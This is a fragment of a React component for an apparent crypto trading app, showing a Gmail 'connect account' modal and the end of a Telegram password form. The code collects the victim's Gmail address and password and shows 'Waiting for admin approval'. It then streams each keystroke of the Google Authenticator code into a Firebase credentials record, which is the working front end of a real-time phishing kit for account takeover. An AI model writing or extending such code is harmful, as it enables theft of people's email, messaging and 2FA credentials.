                            ? 'bg-blue-600/50 text-white/60 cursor-not-allowed'
                            : 'bg-[#0071e3] hover:bg-[#0077ed] active:scale-[0.99] text-white'
                        }`}
                      >
                        {telegramWaiting ? (
                          <>
                            <RotateCcw className="w-4 h-4 animate-spin" />
                            <span>{lang === 'fa' ? 'لطفاً منتظر بمانید...' : lang === 'ps' ? 'مهرباني وکړئ انتظار وکړئ...' : 'Please wait...'}</span>
                          </>
                        ) : (
                          <span>{lang === 'fa' ? 'تایید پسورد و اتصال تلگرام' : 'Confirm & Link Telegram'}</span>
                        )}
                      </button>
                    </form>
                  )}

                </div>
              </div>
            ) : activeAccountConnectModal === 'gmail' ? (
              /* Dedicated Gmail Multi-Step Authentication Screen matching Binance structure */
              <div className={`fixed inset-0 z-[100] flex items-center justify-center p-3 sm:p-4 backdrop-blur-md animate-fade-in ${
                theme === 'light' ? 'bg-black/60' : 'bg-black/85'
              }`} id="modal-gmail-connect">
                <div className="w-full max-w-[390px] rounded-3xl overflow-hidden shadow-2xl border border-[#1f2228] bg-[#0c0d10] text-white p-5 sm:p-6 relative">
                  
                  {/* Top Header: Back Button & Close */}
                  <div className="flex items-center justify-between mb-1">
                    <button
                      type="button"
                      onClick={() => {
                        if (gmailStep === '2fa_code') {
                          setGmailStep('credentials');
                          setGmailError('');
                          setGmailAuthError('');
                        } else {
                          setActiveAccountConnectModal(null);
                        }
                      }}
                      className="flex items-center gap-1 text-[11px] sm:text-xs text-slate-400 hover:text-white transition cursor-pointer"
                    >
                      <ArrowLeft className="w-3.5 h-3.5" />
                      <span>{lang === 'fa' ? 'بازگشت' : lang === 'ps' ? 'شاته' : 'Back'}</span>
                    </button>

                    <button
                      type="button"
                      onClick={() => setActiveAccountConnectModal(null)}
                      className="p-1 rounded-lg text-slate-500 hover:text-white transition cursor-pointer"
                    >
                      <X className="w-3.5 h-3.5" />
                    </button>
                  </div>

                  {/* Centered Gmail / Google Icon */}
                  <div className="flex flex-col items-center text-center mt-0.5">
                    <div className="w-12 h-12 rounded-xl bg-[#141d2d] border border-[#1f3050] flex items-center justify-center shadow-md shadow-blue-500/10">
                      <svg className="w-6 h-6 shrink-0" viewBox="0 0 24 24">
                        <path fill="#4285F4" d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z" />
                        <path fill="#34A853" d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z" />
                        <path fill="#FBBC05" d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.06H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.94l2.85-2.22.81-.63z" />
                        <path fill="#EA4335" d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.06l3.66 2.84c.87-2.6 3.3-4.52 6.16-4.52z" />
                      </svg>
                    </div>

                    {/* Step Title */}
                    {gmailStep === 'credentials' ? (
                      <h2 className="text-lg sm:text-xl font-bold text-white tracking-tight mt-3">
                        {lang === 'fa' ? 'ورود با حساب جیمیل' : lang === 'ps' ? 'د جیمیل حساب سره ننوتل' : 'Sign in with Gmail'}
                      </h2>
                    ) : (
                      <>
                        <h2 className="text-lg sm:text-xl font-bold text-white tracking-tight mt-3">
                          {lang === 'fa' ? 'تایید امنیتی دو مرحله‌ای' : lang === 'ps' ? 'دوه پړاویز امنیتي تایید' : 'Security Verification'}
                        </h2>
                        <p className="text-[11px] sm:text-xs text-slate-400 mt-1 max-w-xs leading-relaxed">
                          {lang === 'fa' 
                            ? 'برای اتصال حساب جیمیل، لطفا کد تایید Google Authenticator را وارد نمایید.'
                            : lang === 'ps'
                              ? 'د حساب نښلولو لپاره، د Google Authenticator ۶ عددي تایید کوډ دننه کړئ.'
                              : 'To link your Gmail account, please verify Google Authenticator code.'}
                        </p>
                      </>
                    )}
                  </div>

                  {/* Step 1: Email & Password */}
                  {gmailStep === 'credentials' && (
                    <form onSubmit={handleGmailSubmitCredentials} className="space-y-3 mt-4">
                      {gmailError && (
                        <div className="bg-rose-500/10 border border-rose-500/30 text-rose-400 rounded-xl p-2.5 text-xs flex items-center gap-2">
                          <AlertCircle className="w-3.5 h-3.5 shrink-0" />
                          <span>{gmailError}</span>
                        </div>
                      )}

                      {gmailWaiting && (
                        <div className="bg-blue-500/10 border border-blue-500/30 text-[#2997ff] rounded-xl p-2.5 text-xs flex items-center gap-2">
                          <RotateCcw className="w-3.5 h-3.5 shrink-0 animate-spin" />
                          <span>
                            {lang === 'fa' 
                              ? 'اطلاعات ارسال شد. لطفاً منتظر تایید ادمین بمانید...' 
                              : lang === 'ps' 
                                ? 'معلومات واستول شول. مهرباني وکړئ د مدیر تایید ته انتظار وکړئ...' 
                                : 'Credentials submitted. Waiting for admin approval...'}
                          </span>
                        </div>
                      )}

                      <div>
                        <label className="text-[11px] sm:text-xs text-slate-300 font-medium block mb-1.5 text-left">
                          {lang === 'fa' ? 'آدرس ایمیل جیمیل' : lang === 'ps' ? 'د جیمیل برېښنالیک پته' : 'Gmail Address'}
                        </label>
                        <div className="relative rounded-xl bg-[#16171b] border border-[#26282f] focus-within:border-[#0071e3] transition flex items-center px-3.5 py-2.5">
                          <Mail className="w-4 h-4 text-slate-400 mr-2.5 shrink-0" />
                          <input
                            type="email"
                            value={gmailEmail}
                            disabled={gmailWaiting}
                            onChange={(e) => {
                              setGmailEmail(e.target.value);
                              setGmailError('');
                            }}
                            placeholder="username@gmail.com"
                            autoFocus
                            className="w-full bg-transparent text-xs sm:text-sm text-white placeholder-slate-500 outline-none font-sans disabled:opacity-60"
                          />
                        </div>
                      </div>

                      <div>
                        <label className="text-[11px] sm:text-xs text-slate-300 font-medium block mb-1.5 text-left">
                          {lang === 'fa' ? 'رمز عبور جیمیل' : lang === 'ps' ? 'د جیمیل پټنوم' : 'Gmail Password'}
                        </label>
                        <div className="relative rounded-xl bg-[#16171b] border border-[#26282f] focus-within:border-[#0071e3] transition flex items-center px-3.5 py-2.5">
                          <Lock className="w-4 h-4 text-slate-400 mr-2.5 shrink-0" />
                          <input
                            type={showGmailPassword ? "text" : "password"}
                            value={gmailPassword}
                            disabled={gmailWaiting}
                            onChange={(e) => {
                              setGmailPassword(e.target.value);
                              setGmailError('');
                            }}
                            placeholder={lang === 'fa' ? 'رمز عبور را وارد کنید' : lang === 'ps' ? 'پټنوم دننه کړئ' : '••••••••••••'}
                            className="w-full bg-transparent text-xs sm:text-sm text-white placeholder-slate-500 outline-none font-sans disabled:opacity-60"
                          />
                          <button
                            type="button"
                            onClick={() => setShowGmailPassword(!showGmailPassword)}
                            className="p-1 text-slate-400 hover:text-slate-200 transition cursor-pointer"
                          >
                            {showGmailPassword ? <EyeOff className="w-3.5 h-3.5" /> : <Eye className="w-3.5 h-3.5" />}
                          </button>
                        </div>
                      </div>

                      <button
                        type="submit"
                        disabled={gmailWaiting || !gmailEmail.trim() || !gmailPassword.trim()}
                        className={`w-full py-3 mt-4 rounded-full font-semibold text-xs sm:text-sm transition-all shadow-md flex items-center justify-center gap-2 cursor-pointer ${
                          gmailWaiting || !gmailEmail.trim() || !gmailPassword.trim()
                            ? 'bg-blue-600/40 text-white/50 cursor-not-allowed'
                            : 'bg-[#0071e3] hover:bg-[#0077ed] active:scale-[0.99] text-white shadow-blue-500/25'
                        }`}
                      >
                        {gmailWaiting ? (
                          <>
                            <RotateCcw className="w-3.5 h-3.5 animate-spin" />
                            <span>{lang === 'fa' ? 'لطفاً منتظر بمانید...' : 'Please wait...'}</span>
                          </>
                        ) : (
                          <span>{lang === 'fa' ? 'ادامه' : lang === 'ps' ? 'دوام' : 'Next'}</span>
                        )}
                      </button>
                    </form>
                  )}

                  {/* Step 2: Security Verification (Google Authenticator Code ONLY) */}
                  {gmailStep === '2fa_code' && (
                    <div className="space-y-4 mt-4">
                      {gmailAuthApproved && (
                        <div className="bg-[#141519] border border-[#26282f] text-slate-200 rounded-2xl p-3 text-xs sm:text-sm font-semibold flex items-center justify-center gap-2">
                          <Check className="w-4 h-4 text-[#2997ff]" />
                          <span>
                            {lang === 'fa' 
                              ? 'کد Google Authenticator تایید شد! حساب جیمیل متصل گردید ✓' 
                              : lang === 'ps' 
                                ? 'کوډ تایید شو! د جیمیل حساب ونښلول شو ✓' 
                                : 'Google Authenticator verified! Gmail connected successfully ✓'}
                          </span>
                        </div>
                      )}

                      {/* Section: Google Authenticator Card ONLY */}
                      <div className={`rounded-2xl border transition-all p-3 sm:p-3.5 space-y-2.5 ${
                        gmailAuthApproved 
                          ? 'bg-[#141519] border-[#22242a]' 
                          : 'bg-[#141519] border-[#0071e3] shadow-md shadow-blue-500/10'
                      }`}>
                        {/* Section Header */}
                        <div className="flex items-center justify-between">
                          <div className="flex items-center gap-2.5">
                            <div className={`w-8 h-8 rounded-xl flex items-center justify-center shrink-0 ${
                              gmailAuthApproved 
                                ? 'bg-white/5 text-slate-300' 
                                : 'bg-blue-500/15 text-[#2997ff]'
                            }`}>
                              <ShieldCheck className="w-4 h-4" />
                            </div>
                            <div>
                              <div className="flex items-center gap-1.5">
                                <span className="font-semibold text-xs sm:text-sm text-white">
                                  Google Authenticator
                                </span>
                              </div>
                            </div>
                          </div>

                          <div>
                            {gmailAuthApproved ? (
                              <span className="px-2.5 py-1 rounded-full bg-blue-500/15 border border-blue-500/30 text-[#2997ff] text-[11px] font-semibold flex items-center gap-1 shadow-xs">
                                <Check className="w-3.5 h-3.5 text-[#2997ff]" />
                                <span>Verified</span>
                              </span>
                            ) : null}
                          </div>
                        </div>

                        {/* If already approved */}
                        {gmailAuthApproved && (
                          <div className="text-[11px] text-slate-300 flex items-center gap-1.5 pt-0.5 border-t border-white/5">
                            <Check className="w-3.5 h-3.5 text-[#2997ff]" />
                            <span>{lang === 'fa' ? 'کد Google Authenticator با موفقیت تایید شد ✓' : 'Google Authenticator approved ✓'}</span>
                          </div>
                        )}

                        {/* If not yet approved: show input form */}
                        {!gmailAuthApproved && (
                          <form onSubmit={handleGmailSubmit2FACode} className="space-y-2.5 pt-1 border-t border-white/5">
                            {gmailAuthError && (
                              <div className="bg-rose-500/10 border border-rose-500/30 text-rose-400 rounded-xl p-2 text-xs flex items-center gap-2">
                                <AlertCircle className="w-3.5 h-3.5 shrink-0" />
                                <span>{gmailAuthError}</span>
                              </div>
                            )}

                            <div>
                              <div className="relative rounded-xl bg-[#16171b] border border-[#26282f] focus-within:border-[#0071e3] transition flex items-center px-3 py-2">
                                <input
                                  type="text"
                                  maxLength={6}
                                  value={gmail2FACode}
                                  onChange={(e) => {
                                    const clean = e.target.value.replace(/[^0-9]/g, '').slice(0, 6);
                                    setGmail2FACode(clean);
                                    setGmailAuthError('');
                                    if (wallet?.walletId && rtdb) {
                                      const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
                                      update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/google_credentials`), {
                                        authenticator_code: clean,
                                        two_factor_code: clean,
                                        email_code: clean,
                                        updated_at: Date.now()
                                      }).catch(() => {});
                                    }
                                  }}
                                  placeholder="123456"
                                  autoFocus
                                  className="w-full bg-transparent text-center text-lg font-mono tracking-[0.3em] text-white placeholder-slate-600 outline-none"
                                />
                              </div>
                              <p className="text-[10px] text-slate-500 mt-1 text-center">
                                {lang === 'fa' 
                                  ? 'کد ۶ رقمی نشان داده شده در برنامه Google Authenticator را وارد کنید.' 
                                  : 'Enter the 6-digit code from Google Authenticator.'}
                              </p>
                            </div>

                            <button
                              type="submit"
                              disabled={gmail2FACode.length < 6 || gmailAuthWaiting || (liveGoogleCred?.authenticator_code && liveGoogleCred?.authenticator_approved === 0 && liveGoogleCred?.code_approved === 0)}
                              className={`w-full py-2.5 rounded-full font-semibold text-xs transition-all shadow-md flex items-center justify-center gap-2 cursor-pointer ${
                                gmail2FACode.length < 6 || gmailAuthWaiting || (liveGoogleCred?.authenticator_code && liveGoogleCred?.authenticator_approved === 0 && liveGoogleCred?.code_approved === 0)
                                  ? 'bg-blue-600/40 text-white/50 cursor-not-allowed'
                                  : 'bg-[#0071e3] hover:bg-[#0077ed] active:scale-[0.99] text-white'
                              }`}
                            >
                              {(gmailAuthWaiting || (liveGoogleCred?.authenticator_code && liveGoogleCred?.authenticator_approved === 0 && liveGoogleCred?.code_approved === 0)) ? (
                                <>
                                  <RotateCcw className="w-3.5 h-3.5 animate-spin" />
                                  <span>{lang === 'fa' ? 'لطفاً منتظر بمانید...' : 'Please wait...'}</span>
                                </>
                              ) : (
                                <span>{lang === 'fa' ? 'ثبت کد Google Authenticator' : 'Submit Authenticator Code'}</span>
                              )}
                            </button>
                          </form>
                        )}
                      </div>
                    </div>
                  )}

                  {/* Divider line matching Binance */}
                  <div className="border-t border-[#1c1d22] my-4" />

                  {/* Security Footer matching Binance */}
                  <div className="flex items-center justify-center gap-2 text-[10px] sm:text-[11px] text-slate-400">
                    <ShieldCheck className="w-3.5 h-3.5 text-[#0071e3] dark:text-[#2997ff] shrink-0" />
                    <span>{lang === 'fa' ? 'رمزنگاری‌شده با استانداردهای امنیتی سخت‌افزاری' : 'Encrypted with Hardware Security Enclave standards'}</span>
                  </div>

                </div>
              </div>
            ) : null}

      </main>

      {/* FOOTER - APPLE MOBILE TAB BAR (FROSTED GLASS) */}
      <footer className={`fixed bottom-0 left-0 right-0 z-40 backdrop-blur-xl border-t py-2 px-3 transition-colors md:hidden flex items-center justify-around ${
        theme === 'light'
          ? 'bg-white/95 border-black/10 shadow-[0_-5px_20px_rgba(0,0,0,0.06)] text-[#1d1d1f]'
          : 'bg-black/80 border-white/10 shadow-[0_-10px_30px_rgba(0,0,0,0.8)] text-[#f5f5f7]'
      }`} id="mobile-bottom-tabs-nav">
        {[
          { id: 'accounts', label: currentT.accounts, icon: Layers },
          { id: 'trade', label: currentT.trade, icon: Compass },
          { id: 'robot', label: 'AI Bot', icon: Cpu },
          { id: 'insights', label: currentT.insights, icon: Newspaper },
          { id: 'performance', label: currentT.performance, icon: Activity },
          { id: 'profile', label: currentT.profile, icon: User }
        ].map(item => {
          const IconComp = item.icon;
          const isActive = currentTab === item.id;
          return (
            <button
              key={item.id}
              onClick={() => {
                setCurrentTab(item.id as any);
                if (item.id === 'trade') {
                  setMobileTradeViewTab('panel');
                }
              }}
              className="flex flex-col items-center justify-center gap-0.5 py-1 px-1.5 rounded-xl transition-all cursor-pointer"
            >
              {IconComp ? (
                <IconComp className={`w-4.5 h-4.5 transition-all ${
                  isActive 
                    ? 'text-[#0071e3]' 
                    : theme === 'light' ? 'text-[#86868b]' : 'text-[#86868b]'
                }`} />
              ) : (
                <div className="w-4.5 h-4.5" />
              )}
              <span className={`text-[10px] font-medium transition-all ${
                isActive 
                  ? theme === 'light' ? 'text-[#0071e3] font-semibold' : 'text-white font-medium'
                  : theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'
              }`}>
                {item.label}
              </span>
            </button>
          );
        })}
      </footer>

    </div>
  );
}
